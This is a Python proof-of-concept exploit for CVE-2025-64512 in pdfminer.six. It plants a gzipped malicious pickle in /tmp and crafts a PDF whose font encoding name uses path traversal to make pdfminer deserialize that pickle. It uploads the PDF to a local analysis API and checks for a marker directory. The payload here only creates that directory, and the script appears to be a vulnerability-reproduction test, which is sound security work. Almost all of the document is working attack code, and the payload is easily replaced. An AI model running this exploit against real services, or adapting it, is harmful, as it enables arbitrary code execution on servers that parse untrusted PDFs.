#!/usr/bin/env python3
"""PoC for CVE-2025-64512: pdfminer.six pickle deserialization via crafted PDF.

The vulnerable _load_data() in cmapdb.py resolves CMap names to
<directory>/<name>.pickle.gz and deserializes them with pickle.loads().
A crafted PDF can specify a CMap name containing path traversal components
(e.g., "../../../../tmp/evil") so that _load_data looks for
/tmp/evil.pickle.gz instead of a file inside pdfminer's cmap/ directory.

We:
1. Create a malicious .pickle.gz at a known path.
2. Craft a minimal PDF whose page references a CMap resource whose name,
   after _load_data constructs the path, resolves to our pickle file.
3. Upload the PDF to the app's /api/v1/analyze endpoint, which calls
   pdfminer.high_level.extract_text, triggering the deserialization.

The pickle payload creates a file inside /tmp/vexds_watch/.
"""
import argparse
import gzip
import io
import os
import pickle
import sys
import time
import urllib.request
import urllib.error

HOST = "127.0.0.1"
PORT = 8000
BASE = f"http://{HOST}:{PORT}"


class _Exploit(object):
    """Pickle payload: creates a file in /tmp/vexds_watch/ when deserialized."""
    def __reduce__(self):
        return (os.makedirs, ("/tmp/vexds_watch/pwned", 0o777, True))


def _make_pickle_gz(benign: bool) -> bytes:
    if benign:
        # Harmless pickle that just produces an empty dict
        return gzip.compress(pickle.dumps({}))
    return gzip.compress(pickle.dumps(_Exploit()))


def _build_malicious_pdf(cmap_name: str) -> bytes:
    """Build a minimal PDF that forces pdfminer to load a CMap named `cmap_name`.

    pdfminer resolves CMap references from the /Encoding entry of a Type0 font.
    When /Encoding is a /Name, pdfminer calls CMapDB.get_cmap(name) which calls
    _load_data(name).  _load_data joins the name with known directories and
    appends '.pickle.gz'.  By embedding path-traversal components in the name
    we redirect it to our planted pickle file.
    """
    # We build the PDF by hand — it's small.
    # Objects:
    #  1 0 obj  – Catalog
    #  2 0 obj  – Pages
    #  3 0 obj  – Page
    #  4 0 obj  – Font (Type0 with malicious Encoding)
    #  5 0 obj  – Resources
    #  6 0 obj  – content stream (just "BT /F1 12 Tf (x) Tj ET")

    objs = []
    offsets = []
    buf = io.BytesIO()

    buf.write(b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n")

    def write_obj(num, data: bytes):
        offsets.append(buf.tell())
        buf.write(f"{num} 0 obj\n".encode())
        buf.write(data)
        buf.write(b"\nendobj\n")

    # 6: content stream
    stream_data = b"BT /F1 12 Tf (x) Tj ET"
    stream_obj = (f"<< /Length {len(stream_data)} >>\nstream\n").encode() + stream_data + b"\nendstream"
    write_obj(6, stream_obj)

    # 5: resources dict referencing the malicious font
    write_obj(5, b"<< /Font << /F1 4 0 R >> >>")

    # 4: Type0 font with malicious /Encoding name
    # The CMap name must be a PDF Name object. PDF names allow
    # arbitrary bytes via #xx hex escapes, but pdfminer's name
    # decoder handles plain ASCII just fine. Forward slashes in
    # PDF names are tricky — they delimit names. We use the
    # #2F hex escape for '/'.
    escaped_name = cmap_name.replace("/", "#2F")
    font_dict = f"""<< /Type /Font
  /Subtype /Type0
  /BaseFont /Malicious
  /Encoding /{escaped_name}
  /DescendantFonts [ << /Type /Font /Subtype /CIDFontType2 /BaseFont /Malicious /CIDSystemInfo << /Registry (Adobe) /Ordering (Identity) /Supplement 0 >> >> ]
>>"""
    write_obj(4, font_dict.encode())

    # 3: page
    write_obj(3, b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 6 0 R /Resources 5 0 R >>")

    # 2: pages
    write_obj(2, b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>")

    # 1: catalog
    write_obj(1, b"<< /Type /Catalog /Pages 2 0 R >>")

    # xref
    xref_offset = buf.tell()
    buf.write(b"xref\n")
    buf.write(f"0 {len(offsets)+1}\n".encode())
    buf.write(b"0000000000 65535 f \n")
    # offsets are for objects 6,5,4,3,2,1 — we wrote them in that order
    # but xref needs them in object-number order 1..6
    # Let's map: obj 6->offsets[0], 5->offsets[1], 4->offsets[2], 3->offsets[3], 2->offsets[4], 1->offsets[5]
    obj_offset = {}
    obj_nums = [6, 5, 4, 3, 2, 1]
    for i, n in enumerate(obj_nums):
        obj_offset[n] = offsets[i]
    for n in range(1, 7):
        buf.write(f"{obj_offset[n]:010d} 00000 n \n".encode())

    buf.write(b"trailer\n")
    buf.write(f"<< /Size {len(offsets)+1} /Root 1 0 R >>\n".encode())
    buf.write(b"startxref\n")
    buf.write(f"{xref_offset}\n".encode())
    buf.write(b"%%EOF\n")

    return buf.getvalue()


def _multipart_encode(fields, files):
    """Build a multipart/form-data body.
    fields: list of (name, value) strings
    files: list of (field_name, filename, content_bytes)
    """
    boundary = "----WebKitFormBoundary7MA4YWxkTrZu0gW"
    body = io.BytesIO()
    for name, value in fields:
        body.write(f"--{boundary}\r\n".encode())
        body.write(f'Content-Disposition: form-data; name="{name}"\r\n\r\n'.encode())
        body.write(value.encode() if isinstance(value, str) else value)
        body.write(b"\r\n")
    for field_name, filename, content in files:
        body.write(f"--{boundary}\r\n".encode())
        body.write(f'Content-Disposition: form-data; name="{field_name}"; filename="{filename}"\r\n'.encode())
        body.write(b"Content-Type: application/pdf\r\n\r\n")
        body.write(content)
        body.write(b"\r\n")
    body.write(f"--{boundary}--\r\n".encode())
    return body.getvalue(), f"multipart/form-data; boundary={boundary}"


def wait_for_server(timeout=15):
    end = time.time() + timeout
    while time.time() < end:
        try:
            req = urllib.request.Request(f"{BASE}/health")
            resp = urllib.request.urlopen(req, timeout=3)
            if resp.status == 200:
                return
        except Exception:
            pass
        time.sleep(0.3)
    print("Server did not become ready", file=sys.stderr)
    sys.exit(1)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument("--benign", action="store_true")
    args = parser.parse_args()

    wait_for_server()

    if args.benign:
        # Send a harmless plain-text PDF — no exploit
        pdf_data = _build_malicious_pdf("Identity-H")  # standard CMap, no traversal
        body, content_type = _multipart_encode(
            [("options", '{"provider": "local", "check_plagiarism": false, "check_ai": false}')],
            [("files", "benign.pdf", pdf_data)],
        )
        req = urllib.request.Request(
            f"{BASE}/api/v1/analyze",
            data=body,
            headers={"Content-Type": content_type},
            method="POST",
        )
        try:
            resp = urllib.request.urlopen(req, timeout=10)
            print(f"{resp.status} {resp.read().decode()}")
        except urllib.error.HTTPError as e:
            print(f"{e.code} {e.read().decode()}")
        return

    # --- Exploit path ---

    # 1. Determine where pdfminer's cmap directory lives so we can compute
    #    the relative traversal from there to /tmp/.
    import pdfminer
    pdfminer_cmap_dir = os.path.join(os.path.dirname(pdfminer.__file__), "cmap")
    # We need to go from pdfminer_cmap_dir up to / then into /tmp/
    # Count depth of pdfminer_cmap_dir from root
    depth = 0
    p = os.path.realpath(pdfminer_cmap_dir)
    while p != "/":
        p = os.path.dirname(p)
        depth += 1

    # Also consider the CMAP_PATH env var fallback: /usr/share/pdfminer/
    # _load_data tries CMAP_PATH first, then the package cmap dir.
    # We'll plant the pickle where both could find it, but the package dir
    # is more reliable. Let's use a fixed absolute path approach:
    # The pickle goes to /tmp/exploit.pickle.gz
    # The CMap name needs to be such that:
    #   os.path.join(cmap_dir, name + ".pickle.gz") == "/tmp/exploit.pickle.gz"
    # So name = "../../...../../tmp/exploit"

    pickle_path = "/tmp/exploit.pickle.gz"
    # Build traversal from pdfminer_cmap_dir
    traversal = "/".join([".."] * depth) + "/tmp/exploit"

    # Write the malicious pickle
    with open(pickle_path, "wb") as f:
        f.write(_make_pickle_gz(benign=False))

    # 2. Build the malicious PDF
    pdf_data = _build_malicious_pdf(traversal)

    # 3. Upload to the app
    body, content_type = _multipart_encode(
        [("options", '{"provider": "local", "check_plagiarism": false, "check_ai": false}')],
        [("files", "malicious.pdf", pdf_data)],
    )
    req = urllib.request.Request(
        f"{BASE}/api/v1/analyze",
        data=body,
        headers={"Content-Type": content_type},
        method="POST",
    )
    try:
        resp = urllib.request.urlopen(req, timeout=15)
        print(f"Response: {resp.status} {resp.read().decode()}")
    except urllib.error.HTTPError as e:
        print(f"HTTP Error: {e.code} {e.read().decode()}")
    except Exception as e:
        print(f"Error: {e}")

    # Check if exploit worked
    time.sleep(0.5)
    if os.path.exists("/tmp/vexds_watch/pwned"):
        print("SUCCESS: /tmp/vexds_watch/pwned was created")
    else:
        print("File not yet created, may need different traversal. Trying CMAP_PATH approach...")
        # Try with CMAP_PATH = /usr/share/pdfminer/ (the first path checked)
        cmap_path_dir = os.environ.get("CMAP_PATH", "/usr/share/pdfminer/")
        depth2 = 0
        p = os.path.realpath(cmap_path_dir) if os.path.exists(cmap_path_dir) else "/usr/share/pdfminer"
        while p != "/":
            p = os.path.dirname(p)
            depth2 += 1
        traversal2 = "/".join([".."] * depth2) + "/tmp/exploit"
        if traversal2 != traversal:
            pdf_data2 = _build_malicious_pdf(traversal2)
            body2, ct2 = _multipart_encode(
                [("options", '{"provider": "local", "check_plagiarism": false, "check_ai": false}')],
                [("files", "malicious2.pdf", pdf_data2)],
            )
            req2 = urllib.request.Request(
                f"{BASE}/api/v1/analyze",
                data=body2,
                headers={"Content-Type": ct2},
                method="POST",
            )
            try:
                resp2 = urllib.request.urlopen(req2, timeout=15)
                print(f"Response2: {resp2.status} {resp2.read().decode()}")
            except Exception as e2:
                print(f"Error2: {e2}")
            time.sleep(0.5)
            if os.path.exists("/tmp/vexds_watch/pwned"):
                print("SUCCESS on second attempt")


if __name__ == "__main__":
    main()
